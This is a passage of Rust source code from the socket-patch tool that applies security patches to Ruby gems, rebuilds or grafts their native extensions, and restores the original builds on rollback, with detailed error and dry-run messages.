                .any(|dir| is_real_dir(&parked_build_path(dir)));
        let unfinished = if parked {
            "; an earlier rebuild did not finish, and apply first puts back the build it parked"
        } else {
            ""
        };
        let detail = match (all_patched, precompiled) {
            (true, false) => format!(
                "{package_key}: dry run: its sources are already patched, but its native \
                 extension was not built from them ({inputs}); apply would rebuild \
                 it{unfinished}"
            ),
            (false, false) => format!(
                "{package_key}: dry run: apply would write its patched sources and rebuild \
                 its native extension from them ({inputs}); no Ruby was run to check that \
                 it can{unfinished}"
            ),
            (true, true) => format!(
                "{package_key}: dry run: its sources are already patched, but the gem's \
                 precompiled extension was not built from them ({inputs}); apply would \
                 rebuild it from the source gem and replace the prebuilt binary with that \
                 build"
            ),
            (false, true) => format!(
                "{package_key}: dry run: apply would write its patched sources, rebuild its \
                 native extension from the source gem and replace the gem's prebuilt binary \
                 with that build ({inputs}); no Ruby was run and nothing was downloaded to \
                 check that it can"
            ),
        };
        return GemApplied {
            caveat: None,
            result: verified,
            warning: Some((REBUILT_CODE.to_string(), detail)),
        };
    }

    let probe = match find_ruby(&copy, env, preflight, scope.precompiled.as_deref()).await {
        Ok(p) => p,
        Err(_) if grafted_for.is_some() => return unchanged().await,
        Err(why) => return unbuildable(why),
    };
    // A copy grafted already: this Ruby's binary is among the grafted ones
    // (or it did not say which Ruby it is), and nothing is left to build.
    // Otherwise it is another Ruby of a shared gem home, and its binary is
    // grafted beside the others.
    if let Some(grafted) = &grafted_for {
        let minor = probe.facts.as_ref().and_then(RubyFacts::minor);
        if minor.is_none_or(|minor| grafted.contains(&minor)) {
            return unchanged().await;
        }
    }
    let job = Job {
        read_scope,
        package_key,
        pkg_path,
        files,
        installed_files: &installed_files,
        sources,
        policy,
        env,
        copy: &copy,
        scope: &scope,
        inputs: &inputs,
    };

    // The source gem holds every build input, where the installed copy may
    // not (a build deletes what it no longer needs; a precompiled gem never
    // shipped them): the extension is rebuilt from it when it can be had.
    let record = StagedRecord {
        read_scope,
        package_key,
        pkg_path,
        scope: &scope,
        files,
        sources,
    };
    let staged = match &source {
        None => Err(StageFailure::NoArchive(unnamed())),
        Some(source) => match gems.archive(&copy.home, source).await {
            Err(why) => Err(StageFailure::NoArchive(why)),
            Ok(archive) => {
                build_from_source_gem(&copy, &probe, source, archive, &gems, env, Some(&record))
                    .await
            }
        },
    };
    let failure = match staged {
        Ok((stage, built)) => {
            // A gem RubyGems built loads what its build leaves in the
            // extension dir. A build that leaves nothing there (and nothing
            // Ruby loads in the gem's tree: `in_tree_products`) made
            // nothing to install, and moving its empty dir in would pass
            // for a build of the patch (#2144).
            let nothing_built = !precompiled && {
                let dir = built.extension_dir.clone();
                crate::utils::fs::run_blocking(move || artifact_rels(&dir).is_empty()).await
            };
            let applied = if nothing_built {
                job.write_without_build(&absent, NOTHING_BUILT).await
            } else if precompiled {
                graft_into_copy(&job, &probe, &built, &absent).await
            } else {
                move_into_copy(&job, &probe, &built, &absent).await
            };
            close_stage(stage, &copy).await;
            return applied;
        }
        Err(failure) => failure,
    };
    let remedy = match (&failure, &source) {
        (StageFailure::NoArchive(_), Some(source)) => Some(gems.remedy(&copy.home, source)),
        _ => None,
    };
    match failure {
        // Another run is building this gem: nothing else is tried.
        StageFailure::Busy(why) => unbuildable(why),
        // A build of the installed tree would read as little: the patch's
        // native part has nothing to take effect in on this install.
        StageFailure::NotRead => job.write_without_build(&absent, NOT_READ).await,
        // A gem RubyGems built can still be built where it is installed,
        // as it was before there was a stage: nothing was written yet.
        failure if !precompiled => {
            rebuild_in_place(&job, &probe, &absent, &failure, remedy.as_deref()).await
        }
        StageFailure::Build(diagnostic) => {
            // The source gem the stage was built from, by name and
            // version: what the same build is run with outside this tool.
            let install = match &source {
                Some(source) => format!(
                    "gem install {} -v {} --platform ruby",
                    source.name, source.version
                ),
                None => format!(
                    "gem install {} --platform ruby",
                    gem_name_of(&copy.full_name)
                ),
            };
            refusal(
                package_key,
                pkg_path,
                BUILD_FAILED_CODE,
                format!(
                    "the native extension did not build from the patched sources ({inputs}); \
                     nothing of the installed gem was changed. {} was installed precompiled, \
                     so nothing of it was built on this machine before: the rebuild needs \
                     what `{install}` needs, which is a compiler toolchain, the Ruby headers \
                     and the libraries the gem builds against. The lines below say what \
                     failed; when they name something as missing, install it and apply \
                     again.\n{diagnostic}",
                    copy.full_name
                ),
            )
        }
        failure => needs_source_gem(source.as_ref(), failure.describe(), remedy.is_some()),
    }
}

/// The refusal of a record that changes build inputs the installed copy of
/// a gem RubyGems built no longer holds (`absent`), when the extension
/// cannot be rebuilt from the source gem that packs them (`why`).
fn absent_inputs_detail(
    inputs: &str,
    absent: &[String],
    why: &str,
    remedy: Option<&str>,
) -> String {
    let remedy = remedy.map(|r| format!(" {r}")).unwrap_or_default();
    format!(
        "the patch changes native-extension sources ({inputs}), and the installed gem does not \
         hold {} (a build removes what it is done with), so the extension can only be rebuilt \
         from the source gem, and that cannot be done here: {why}; nothing was written.{remedy}",
        absent.join(", ")
    )
}

/// Write the patched sources and rebuild the extension from the installed
/// copy's own tree ([`rebuild`]): what is left to a gem RubyGems built when
/// it could not be rebuilt from its source gem (`staged` says why, `remedy`
/// what would get the archive). A failed build puts the sources and the
/// previous build back, and its error names both failures. A record that
/// changes a build input the copy no longer holds (`absent`) cannot be
/// built this way: nothing here has the file's content to check the record
/// against.
async fn rebuild_in_place(
    job: &Job<'_>,
    probe: &Probe,
    absent: &[String],
    staged: &StageFailure,
    remedy: Option<&str>,
) -> GemApplied {
    if !absent.is_empty() {
        return job.refuse(
            UNSUPPORTED_CODE,
            absent_inputs_detail(job.inputs, absent, &staged.describe(), remedy),
        );
    }
    let originals = job.originals().await;
    let result = job.write_sources(&originals).await;
    if !result.success {
        return GemApplied {
            caveat: None,
            result,
            warning: None,
        };
    }
    // What the source gem's build showed of this gem's build.
    let nothing = SeenInStage::default();
    let seen = match staged {
        StageFailure::InTree { seen, .. } => seen,
        _ => &nothing,
    };
    match rebuild(job.copy, probe, job.scope, job.files, job.env, true, seen).await {
        Ok(()) => job.built(result),
        // The previous build is back, and the sources stay written.
        Err(NotRebuilt::NotOfPatch(why)) => job.not_compiled(result, &why),
        Err(NotRebuilt::Failed(diagnostic)) => {
            // An installed tree may no longer hold what its build needs
            // (nokogiri's deletes `ports/`): the source gem would.
            let remedy = remedy.map(|r| format!(" {r}")).unwrap_or_default();
            let both = match staged {
                StageFailure::Build(first) => format!(
                    " A rebuild from its source gem was tried first and failed \
                     too:\n{first}\nThen, from the installed gem's own files:"
                ),
                other => format!(
                    " It was built from the installed gem's own files, which a build can \
                     leave incomplete, because it could not be rebuilt from its source gem \
                     ({}).{remedy}",
                    other.describe()
                ),
            };
            let detail = format!(
                "the native extension did not build from the patched sources ({}); the \
                 sources and the previous build were put back. The lines below say what \
                 failed: when it is a missing compiler, the Ruby headers or a library the \
                 gem builds against, install that and apply again; otherwise use \
                 `socket-patch scan --mode hosted`.{both}\n{diagnostic}",
                job.inputs
            );
            job.not_built(result, &originals, detail).await
        }
    }
}

/// Put a staged build into a copy RubyGems built: its sources are written
/// in place, and the staged build takes the place of its extension dir
/// ([`install_staged_build`]). A step that fails leaves the copy as it was.
async fn move_into_copy(
    job: &Job<'_>,
    probe: &Probe,
    built: &StagedBuild,
    absent: &[String],
) -> GemApplied {
    let originals = job.originals().await;
    let result = job.write_sources(&originals).await;
    if !result.success {
        return GemApplied {
            caveat: None,
            result,
            warning: None,
        };
    }
    let installed = {
        let (copy, probe, scope) = (job.copy.clone(), probe.clone(), job.scope.clone());
        let (files, built, absent) = (job.files.clone(), built.clone(), absent.to_vec());
        crate::utils::fs::run_blocking(move || {
            install_staged_build(&copy, &probe, &scope, &files, &built, Some(&absent))
        })
        .await
    };
    match installed {
        Ok(()) => job.built(result),
        Err(why) => {
            let detail = format!(
                "the native extension was rebuilt from the patched sources ({}), but {why}; \
                 the sources and the previous build were put back.",
                job.inputs
            );
            job.not_built(result, &originals, detail).await
        }
    }
}

/// Put a staged build into a precompiled copy: the record's files are
/// written into the copy, and each prebuilt binary the owning Ruby loads is
/// replaced by the build's ([`plan_graft`]), after the originals are backed
/// up. A step that fails leaves the copy as it was.
async fn graft_into_copy(
    job: &Job<'_>,
    probe: &Probe,
    built: &StagedBuild,
    absent: &[String],
) -> GemApplied {
    let (copy, inputs) = (job.copy, job.inputs);
    let planned = {
        let (copy, probe, built) = (copy.clone(), probe.clone(), built.clone());
        crate::utils::fs::run_blocking(move || plan_graft(&copy, &probe, &built)).await
    };
    let unplaceable = |why: String| {
        job.refuse(
            UNSUPPORTED_CODE,
            format!(
                "the patch changes native-extension sources ({inputs}) of the precompiled gem \
                 {}, and its extension was rebuilt from the source gem, but the build cannot \
                 take the place of the gem's prebuilt binary: {why}; nothing was written.",
                copy.full_name
            ),
        )
    };
    let grafts = match planned {
        Ok(grafts) => grafts,
        Err(why) => return unplaceable(why),
    };
    let made_backup = {
        let (copy, grafts, absent) = (copy.clone(), grafts.clone(), absent.to_vec());
        crate::utils::fs::run_blocking(move || back_up_prebuilt(&copy, &grafts, &absent)).await
    };
    let made_backup = match made_backup {
        Ok(made) => made,
        Err(e) => {
            let stage = copy.gem_dir.join(format!("{BACKUP_DIR}.tmp"));
            let _ = crate::utils::fs::run_blocking(move || remove_dir_if_exists(&stage)).await;
            return unplaceable(format!("the prebuilt binary could not be backed up ({e})"));
        }
    };
    let drop_new_backup = || async {
        if made_backup {
            let backup = copy.gem_dir.join(BACKUP_DIR);
            let _ = crate::utils::fs::run_blocking(move || remove_dir_if_exists(&backup)).await;
        }
    };
    let originals = job.originals().await;
    let result = job.write_sources(&originals).await;
    if !result.success {
        drop_new_backup().await;
        return GemApplied {
            caveat: None,
            result,
            warning: None,
        };
    }
    let grafted = {
        let (copy, scope) = (copy.clone(), job.scope.clone());
        let (files, grafts) = (job.files.clone(), grafts.clone());
        crate::utils::fs::run_blocking(move || graft_binaries(&copy, &scope, &files, &grafts)).await
    };
    match grafted {
        Ok(()) => job.built(result),
        Err(e) => {
            drop_new_backup().await;
            let detail = format!(
                "the native extension was rebuilt from the patched sources ({inputs}), but \
                 the build could not replace the gem's prebuilt binary ({e}); the sources and \
                 the prebuilt binary were put back."
            );
            job.not_built(result, &originals, detail).await
        }
    }
}

/// Put the files a failed gem apply wrote back to the bytes they held
/// before it (a file it created is removed). Best effort: the apply already
/// fails.
async fn revert_sources(
    pkg_path: &Path,
    originals: &[(String, Option<Vec<u8>>)],
    written: &[String],
) {
    for key in written {
        let Some((_, before)) = originals.iter().find(|(k, _)| k == key) else {
            continue;
        };
        match before {
            Some(bytes) => {
                let hash = compute_git_sha256_from_bytes(bytes);
                let _ = apply_file_patch_at(pkg_path, key, bytes, &hash).await;
            }
            None => {
                let _ =
                    crate::utils::fs::remove_file(&pkg_path.join(normalize_file_path(key))).await;
            }
        }
    }
}

/// After `rollback` put a gem copy's sources back: put its original compiled
/// extension back too. The backup [`apply_gem_package_patch`] took is
/// restored whenever it exists: it is this gem version's install-time build
/// (for a precompiled copy, the prebuilt binaries the gem shipped), right
/// whether the current build is socket-patch's (marker present) or one
/// whose marker never got written. Without a backup, a copy carrying a
/// socket-patch build (a marker) is rebuilt from the restored sources: from
/// its source gem when that can be had, else in place. A precompiled copy
/// without its backup is not rebuilt (that would not give the prebuilt
/// binaries back): the error names `gem pristine`, which reinstalls them.
/// A rebuild an earlier run did not finish is put right first
/// ([`recover_interrupted_rebuild`]), so the build parked by it is back
/// before any of that. `Ok(true)` when a build was restored, `Ok(false)`
/// when the copy carries neither.
pub async fn restore_original_build(pkg_path: &Path, env: &RubyEnv) -> Result<bool, String> {
    let Some(copy) = GemCopy::of(pkg_path) else {
        return Ok(false);
    };
    let recovered = recover_interrupted_rebuild(&copy)
        .await
        .map_err(|e| recovery_refusal(&copy, &e))?;
    let backup = copy.gem_dir.join(BACKUP_DIR);
    let pristine_hint = format!(
        "run `gem pristine {} --extensions`",
        gem_name_of(&copy.full_name)
    );
    // What the copy carries. Only "not there" says it has no backup and no
    // marker: one that cannot be probed or read may be all that says the
    // compiled code is not the gem's own, and taking it for absent would
    // report a copy with nothing to restore, or rebuild over a backup that
    // was never put back.
    let carried = {
        let (gem_dir, backup) = (copy.gem_dir.clone(), backup.clone());
        crate::utils::fs::run_blocking(move || -> std::io::Result<_> {
            refuse_link(&backup, "a backup this tool made")?;
            if try_entry_type(&backup.join(BACKUP_INFO))?.is_some() {
                // The backup is this gem version's install-time build
                // whatever the marker says, or fails to say.
                return Ok((true, read_marker_sync(&gem_dir)));
            }
            Ok((false, read_marker_strict(&gem_dir)?))
        })
        .await
    };
    let (has_backup, marker) =
        carried.map_err(|e| format!("{e}; left as it is, {pristine_hint}"))?;
    if has_backup {
        let c = copy.clone();
        return crate::utils::fs::run_blocking(move || restore_backup(&c, marker.as_ref()))
            .await
            .map(|()| true)
            .map_err(|e| {
                format!(
                    "could not put the original native extension build back ({e}); run `gem \
                     pristine {} --extensions` to rebuild it",
                    gem_name_of(&copy.full_name)
                )
            });
    }
    let Some(marker) = marker else {
        return Ok(recovered);
    };
    if marker.grafted {
        return Err(format!(
            "the gem's prebuilt binary still holds the patched build, and the backup of the \
             original is gone; run `gem pristine {}` to reinstall the gem as it shipped",
            gem_name_of(&copy.full_name)
        ));
    }
    if !env.rebuild {
        return Err(format!(
            "the compiled extension still holds the patched build, and no backup of the \
             original is left to restore without a rebuild (--no-gem-native-rebuild); \
             {pristine_hint}"
        ));
    }
    // No backup: rebuild from the restored sources.
    let found = match rebuild_preflight(&copy, env, false).await {
        Ok(preflight) => find_ruby(&copy, env, preflight, None).await,
        Err(why) => Err(why),
    };
    let probe = found.map_err(|why| {
        format!(
            "the compiled extension still holds the patched build and cannot be rebuilt here \
             ({why}); run `gem pristine {} --extensions`",
            gem_name_of(&copy.full_name)
        )
    })?;
    let rebuilt = match rebuild_unpatched_from_source_gem(&copy, &probe, env).await {
        Ok(rebuilt) => rebuilt,
        Err(seen) => {
            let scope = NativeScope::default();
            rebuild(&copy, &probe, &scope, &HashMap::new(), env, false, &seen)
                .await
                .map_err(NotRebuilt::into_detail)
        }
    };
    rebuilt.map_err(|diagnostic| {
        format!(
            "the extension did not rebuild from the restored sources; run `gem pristine \
             {} --extensions`.\n{diagnostic}",
            gem_name_of(&copy.full_name)
        )
    })?;
    let _ = tokio::fs::remove_file(copy.gem_dir.join(MARKER_FILE)).await;
    Ok(true)
}

/// Rebuild `copy`'s extension from its source gem as it shipped (no record
/// over it), for a rollback that has no backup of the original build.
/// `Err` when it cannot be built from the source gem
/// ([`build_from_source_gem`]): the in-place rebuild is what is left, and
/// the error holds what the staged build showed of the gem's build
/// ([`StageFailure::InTree`]), for [`rebuild`] to go by.
async fn rebuild_unpatched_from_source_gem(
    copy: &GemCopy,
    probe: &Probe,
    env: &RubyEnv,
) -> Result<Result<(), String>, SeenInStage> {
    let spec_text = crate::utils::fs::read_regular_to_string(&copy.spec_path)
        .await
        .map_err(|_| SeenInStage::default())?;
    let facts = SpecFacts::of(&spec_text, &copy.full_name);
    let source = facts
        .release
        .filter(|_| facts.extensions.declared)
        .ok_or_else(SeenInStage::default)?;
    let gems = GemSource::of(&env.cwd, env.offline).await;
    let archive = gems
        .archive(&copy.home, &source)
        .await
        .map_err(|_| SeenInStage::default())?;
    let (stage, built) =
        match build_from_source_gem(copy, probe, &source, archive, &gems, env, None).await {
            Ok(staged) => staged,
            Err(StageFailure::Busy(why)) => return Ok(Err(why)),
            Err(StageFailure::InTree { seen, .. }) => return Err(seen),
            Err(_) => return Err(SeenInStage::default()),
        };
    let moved_in = {
        let (copy, probe) = (copy.clone(), probe.clone());
        crate::utils::fs::run_blocking(move || {
            let scope = NativeScope::default();
            install_staged_build(&copy, &probe, &scope, &HashMap::new(), &built, None)
        })
        .await
    };
    close_stage(stage, copy).await;
    Ok(moved_in)
}

/// The apply of a record that brings a precompiled copy its compiled code
/// ([`brings_own_build`]): the record's files are written as they are.
struct OwnBuildApply<'a> {
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &'a str,
    pkg_path: &'a Path,
    sources: &'a PatchSources<'a>,
    dry_run: bool,
    policy: MismatchPolicy,
    copy: &'a GemCopy,
    /// The ruby gem's record of the same version, when the manifest holds
    /// one: a build made for it is undone first ([`ruby_build_to_undo`]).
    ruby_record: Option<RubyRecord<'a>>,
}

impl OwnBuildApply<'_> {
    async fn plain(&self, files: &HashMap<String, PatchFileInfo>, dry_run: bool) -> GemApplied {
        plain_apply(
            self.read_scope,
            self.package_key,
            self.pkg_path,
            files,
            self.sources,
            dry_run,
            self.policy,
        )
        .await
    }

    /// Whether the patched content of every file of `files` can be had,
    /// whole: its blob is stored and holds the content the record names. A
    /// record that cannot be written whole is not worth undoing a build
    /// for, and a blob that is cut short or damaged would fail the write
    /// after the build is gone.
    async fn every_blob_is_whole(&self, files: &HashMap<String, PatchFileInfo>) -> bool {
        for entry in files.values() {
            let hash = entry.after_hash.as_str();
            if hash.is_empty() {
                continue;
            }
            if !crate::patch::apply::is_valid_blob_hash(hash) {
                return false;
            }
            let whole = match self.sources.mem_blobs.and_then(|m| m.get(hash)) {
                Some(bytes) => compute_git_sha256_from_bytes(bytes).eq_ignore_ascii_case(hash),
                None => crate::patch::apply::read_blob_entry(&self.sources.blobs_path.join(hash))
                    .await
                    .is_ok_and(|bytes| {
                        compute_git_sha256_from_bytes(&bytes).eq_ignore_ascii_case(hash)
                    }),
            };
            if !whole {
                return false;
            }
        }
        true
    }

    /// Apply `files` to the copy.
    ///
    /// 5.2.0 took such a record's C sources for build inputs: it wrote
    /// the record's files, then built the source gem and put that build's
    /// library over the record's own, for the Ruby that ran `apply`. That
    /// file holds neither content of the record since, so every later
    /// command failed on the copy. Here the binary that build replaced is
    /// put back first ([`replaced_binaries`], [`restore_backup`]), but only
    /// when the record then applies: with those binaries left out, the
    /// rest of the record passes a dry run under this run's own mismatch
    /// policy, and every blob it writes is stored whole. Any other copy is left
    /// as it is and fails as it did, with the build that runs the patched
    /// source still in place.
    ///
    /// A dry run puts nothing back. It reports what the run would do: the
    /// rest of the record as it stands, and each binary the run restores
    /// first as a file to patch.
    ///
    /// A build made for the ruby gem's record of the same version is undone
    /// with everything else that record wrote into the copy
    /// ([`ruby_build_to_undo`]), under the same conditions: the copy was
    /// patched through that record while the platform gem's own patch was
    /// not published yet.
    async fn apply(self, files: &HashMap<String, PatchFileInfo>) -> GemApplied {
        let copy = self.copy;
        // A build an earlier run started for this copy and did not finish
        // left its stage, and may have parked the previous build.
        if !self.dry_run {
            if let Err(e) = recover_interrupted_rebuild(copy).await {
                return refusal(
                    self.package_key,
                    self.pkg_path,
                    UNSUPPORTED_CODE,
                    format!("{}; nothing was written", recovery_refusal(copy, &e)),
                );
            }
        }
        if let Some(done) = self.undo_ruby_build(files).await {
            return done;
        }
        // A refused source-record undo must not fall through to the old
        // binary-only repair. That would drop the backup while leaving
        // the source record's other changes installed.
        let protected = protects_source_build(self.pkg_path, self.ruby_record, files).await;
        let replaced = if protected {
            Vec::new()
        } else {
            replaced_binaries(copy, files).await.unwrap_or_default()
        };
        if !replaced.is_empty() && self.every_blob_is_whole(files).await {
            let mut rest = files.clone();
            rest.retain(|key, _| !replaced.contains(key));
            let would = self.plain(&rest, true).await;
            if would.result.success {
                if self.dry_run {
                    let mut would = would;
                    // The run writes each of these once what the build
                    // replaced is back. That is content the record knows,
                    // so each is reported as verify reports a file ready
                    // to patch, not as one whose content matched nothing
                    // and was overwritten.
                    would
                        .result
                        .files_verified
                        .extend(replaced.iter().map(|file| {
                            crate::patch::apply::VerifyResult {
                                file: file.clone(),
                                status: crate::patch::apply::VerifyStatus::Ready,
                                message: Some(
                                    "a build of an earlier socket-patch is replaced by the \
                                 patch's own binary"
                                        .to_string(),
                                ),
                                current_hash: None,
                                expected_hash: None,
                                target_hash: Some(files[file].after_hash.clone()),
                                permissions_only: false,
                            }
                        }));
                    return would;
                }
                let c = copy.clone();
                let restored = crate::utils::fs::run_blocking(move || {
                    restore_backup(&c, read_marker_sync(&c.gem_dir).as_ref())
                })
                .await;
                if let Err(e) = restored {
                    return refusal(
                        self.package_key,
                        self.pkg_path,
                        RESTORE_FAILED_CODE,
                        format!(
                            "an earlier socket-patch built over a binary this patch brings \
                             ({}), and what that build replaced could not be put back ({e}); \
                             part of it may be back, and nothing of the patch was written. \
                             Run `gem pristine {}` to reinstall the gem as it shipped, then \
                             apply again",
                            replaced.join(", "),
                            gem_name_of(&copy.full_name)
                        ),
                    );
                }
            }
        }
        let mut applied = self.plain(files, self.dry_run || protected).await;
        if let Some(ruby) = self.ruby_record.filter(|_| protected) {
            if let Some(detail) = self.undo_refusal(ruby, files, applied.result.success).await {
                if let Some(error) = applied.result.error.as_mut() {
                    error.push_str(". ");
                    error.push_str(&detail);
                    return applied;
                }
                return refusal(self.package_key, self.pkg_path, UNSUPPORTED_CODE, detail);
            }
        }
        if applied.result.success && !self.dry_run {
            let (c, files) = (copy.clone(), files.clone());
            crate::utils::fs::run_blocking(move || drop_graft_leftovers(&c, &files)).await;
        } else if !applied.result.success {
            // A backup alone cannot tell a local edit from our build.
            let mismatches: Vec<_> = applied
                .result
                .files_verified
                .iter()
                .filter(|verified| {
                    verified.status == crate::patch::apply::VerifyStatus::HashMismatch
                })
                .map(|verified| normalize_file_path(&verified.file).to_owned())
                .collect();
            let c = copy.clone();
            let reason = crate::utils::fs::run_blocking(move || {
                let marker = read_marker_sync(&c.gem_dir).filter(|m| m.grafted);
                let backup = c.gem_dir.join(BACKUP_DIR);
                let info = refuse_link(&backup, "a backup this tool made").ok()
                    .and_then(|()| read_backup_info(&backup)).filter(|info| info.grafted);
                for file in mismatches {
                    if let Some(m) = marker.as_ref().filter(|m| m.lib_artifacts.contains_key(&file)) {
                        return Some(if graft_still_installed(&c, m, &file) {
                            "That file holds a build socket-patch made from the gem's source, and it was not undone here"
                        } else {
                            "That binary has changed locally since socket-patch built it"
                        });
                    }
                    if info.as_ref().is_some_and(|info| info.lib_files.contains(&file)) {
                        return Some("The original binary is backed up, but the installed build cannot be verified");
                    }
                }
                None
            }).await;
            if let (Some(reason), Some(error)) = (reason, applied.result.error.as_mut()) {
                let name = gem_name_of(&copy.full_name);
                error.push_str(&format!(
                    ". {reason}. Save any local changes before running `bundle pristine {name}` \
                     (or `gem pristine {name}`) to reinstall the gem as it shipped, then apply again"
                ));
            }
        }
        applied
    }

    /// Explain a source build kept in place. Reinstalling the gem cannot
    /// repair a damaged cache entry or a failed download.
    async fn undo_refusal(
        &self,
        ruby: RubyRecord<'_>,
        files: &HashMap<String, PatchFileInfo>,
        otherwise_applies: bool,
    ) -> Option<String> {
        let reinstall = |why: &str| {
            let name = gem_name_of(&self.copy.full_name);
            format!(
                "{why}. Save any local changes before reinstalling with `bundle pristine {name}` or `gem pristine {name}`"
            )
        };
        if ruby.ambiguous {
            return Some(reinstall(
                "The source records do not identify one set of installed changes",
            ));
        }
        let blobs = self.sources.blobs_path;
        let mut needed = ruby
            .missing_before_blobs(
                self.pkg_path,
                self.package_key,
                files,
                blobs,
                UndoFor::Apply,
            )
            .await;
        needed.sort_unstable();
        if let Some(failures) = ruby.original_failures {
            for hash in &needed {
                if let Some(reason) = failures.get(hash) {
                    return Some(format!(
                        "The original blob {hash} {reason}. Use `socket-patch repair` for damaged cached blobs"
                    ));
                }
            }
        }
        for hash in &needed {
            if tokio::fs::symlink_metadata(blobs.join(hash)).await.is_ok() {
                return Some(format!(
                    "The original blob {hash} is damaged or unreadable. Run `socket-patch repair`"
                ));
            }
        }
        if !needed.is_empty() {
            return Some(reinstall(
                "An original blob needed to undo the source build is missing. Run `socket-patch apply` online. For damaged cached blobs use `socket-patch repair`",
            ));
        }
        otherwise_applies.then(|| reinstall("The source patch's build could not be undone safely"))
    }

    /// The first step of [`Self::apply`] on a copy that holds a build made
    /// for the ruby gem's record: undo that record there, when the record
    /// `files` then applies. Return the completed result, or `None` when
    /// there is no such build or the undo cannot start safely.
    async fn undo_ruby_build(&self, files: &HashMap<String, PatchFileInfo>) -> Option<GemApplied> {
        let ruby = self.ruby_record?;
        let undo = ruby_build_to_undo(
            self.read_scope,
            self.copy,
            self.pkg_path,
            files,
            ruby,
            self.sources.blobs_path,
            UndoFor::Apply,
        )
        .await?;
        if !self.every_blob_is_whole(files).await {
            return Some(refusal(
                self.package_key,
                self.pkg_path,
                UNSUPPORTED_CODE,
                "A patched blob for the platform gem is missing or damaged. Run `socket-patch repair`".to_owned(),
            ));
        }
        let mut rest = files.clone();
        rest.retain(|key, _| !undo.rewritten.contains(key));
        let mut would = self.plain(&rest, true).await;
        if !would.result.success {
            return None;
        }
        if self.dry_run {
            // The run writes each of these once the build made for the
            // ruby gem's record is undone, from content the record knows.
            would
                .result
                .files_verified
                .extend(
                    undo.rewritten
                        .iter()
                        .map(|file| crate::patch::apply::VerifyResult {
                            file: file.clone(),
                            status: crate::patch::apply::VerifyStatus::Ready,
                            message: Some(
                                "the build made for the ruby gem's patch is undone first"
                                    .to_string(),
                            ),
                            current_hash: None,
                            expected_hash: None,
                            target_hash: Some(files[file].after_hash.clone()),
                            permissions_only: false,
                        }),
                );
            return Some(would);
        }
        let undone = undo
            .run(
                self.read_scope,
                self.copy,
                self.pkg_path,
                ruby.key,
                self.sources.blobs_path,
            )
            .await;
        Some(match undone {
            Ok(()) => self.plain(files, false).await,
            Err(why) => refusal(
                self.package_key,
                self.pkg_path,
                RESTORE_FAILED_CODE,
                format!("{why}, then apply again"),
            ),
        })
    }
}

/// The ruby gem's record of a gem version (its manifest purl and files),
/// handed to the apply and the rollback of a platform gem's own record:
/// a precompiled copy may have been patched through it before its own
/// platform's patch was published ([`ruby_build_to_undo`]).
#[derive(Debug, Clone, Copy)]
pub struct RubyRecord<'a> {
    pub key: &'a str,
    pub files: &'a HashMap<String, PatchFileInfo>,
    original_failures: Option<&'a HashMap<String, &'static str>>,
    // The marker identifies the build, but no one record accounts for
    // all its installed changes. Select the platform and keep the build.
    ambiguous: bool,
}

impl<'a> RubyRecord<'a> {
    pub fn new(key: &'a str, files: &'a HashMap<String, PatchFileInfo>) -> Self {
        Self {
            key,
            files,
            original_failures: None,
            ambiguous: false,
        }
    }

    /// Of `records` (the manifest's records of one gem version), the ruby
    /// gem's, for the apply or the rollback of `key`. `None` when `key` is
    /// that record itself or there is none. This is a manifest lookup.
    /// Use [`Self::for_graft`] to identify a build in an installed copy.
    pub fn beside(
        key: &str,
        records: impl IntoIterator<Item = (&'a str, &'a HashMap<String, PatchFileInfo>)>,
    ) -> Option<RubyRecord<'a>> {
        if is_ruby_platform_record(key) {
            return None;
        }
        // The first by purl, whatever order the manifest's map yields.
        records
            .into_iter()
            .filter(|(other, _)| *other != key && is_ruby_platform_record(other))
            .min_by_key(|(other, _)| *other)
            .map(|(key, files)| Self::new(key, files))
    }

    /// The ruby record that supplied this copy's build. A manifest can
    /// name both the unqualified gem and its explicit ruby platform.
    pub async fn for_graft(
        pkg_path: &Path,
        key: &str,
        records: impl IntoIterator<Item = (&'a str, &'a HashMap<String, PatchFileInfo>)>,
    ) -> Option<Self> {
        use std::cmp::Reverse;
        use std::collections::BTreeSet;

        if is_ruby_platform_record(key) {
            return None;
        }
        let mut own = None;
        let mut candidates = Vec::new();
        for (other, files) in records {
            if other == key {
                own = Some(files);
            } else if is_ruby_platform_record(other) {
                candidates.push(Self::new(other, files));
            }
        }
        if candidates.is_empty() {
            return None;
        }
        let (marker, covered) = read_graft(pkg_path).await?;
        candidates.retain(|record| built_for(&marker, record.files));
        let first = *candidates.first()?;
        let own_matches = if let Some(files) = own {
            // A platform patch without all the binaries builds its own
            // extension. Ordinary rollback restores that build.
            if !InstalledGem::at(pkg_path)
                .await
                .brings_own_build(key, files)
            {
                return None;
            }
            if covered
                && candidates.len() == 1
                && platform_replaced_source_build(pkg_path, &marker, files, first.files).await
            {
                return None;
            }
            // Even identical edits need the source undo if the platform
            // repair would leave an added input or another library behind.
            covered
                && built_for(&marker, files)
                && marker.lib_artifacts.keys().all(|lib| {
                    files.iter().any(|(file, entry)| {
                        !entry.is_permissions_only() && normalize_file_path(file) == lib
                    })
                })
        } else {
            false
        };
        if candidates.len() == 1 && !own_matches {
            return Some(first);
        }

        // A 5.2.0 build over the platform record's binaries can have the
        // same native inputs as the ruby record. Two ruby records can too.
        // Require one record to account for every installed extra change.
        let mut installed = BTreeSet::new();
        let mut uncertain = BTreeSet::new();
        let mut ranked = Vec::new();
        for record in candidates {
            let mut hits = BTreeSet::new();
            let mut missing = 0;
            for (file, entry) in record.files {
                let path = normalize_file_path(file);
                if marker.sources.contains_key(path) || entry.is_permissions_only() {
                    continue;
                }
                if !is_safe_relative_subpath(path) {
                    uncertain.insert(path);
                    continue;
                }
                match crate::patch::file_hash::compute_file_git_sha256(pkg_path.join(path)).await {
                    // A file the platform patch can account for does not
                    // distinguish a sibling with an identical edit.
                    Ok(hash)
                        if own_matches
                            && own.is_some_and(|files| platform_knows(files, path, &hash)) => {}
                    Ok(hash) if hash.eq_ignore_ascii_case(&entry.after_hash) => {
                        hits.insert((path, &entry.before_hash, &entry.after_hash));
                    }
                    Ok(hash) if hash.eq_ignore_ascii_case(&entry.before_hash) => {}
                    Err(error) if crate::patch::apply::is_missing_path(&error) => missing += 1,
                    _ => {
                        uncertain.insert(path);
                    }
                }
            }
            ranked.push((Reverse(hits.len()), missing, record.key, record));
            installed.extend(hits);
        }
        let (Reverse(hits), _, _, mut record) = ranked
            .into_iter()
            .min_by_key(|(hits, missing, key, _)| (*hits, *missing, *key))?;
        for (path, _, _) in &installed {
            uncertain.remove(path);
        }
        record.ambiguous = hits != installed.len() || !uncertain.is_empty();
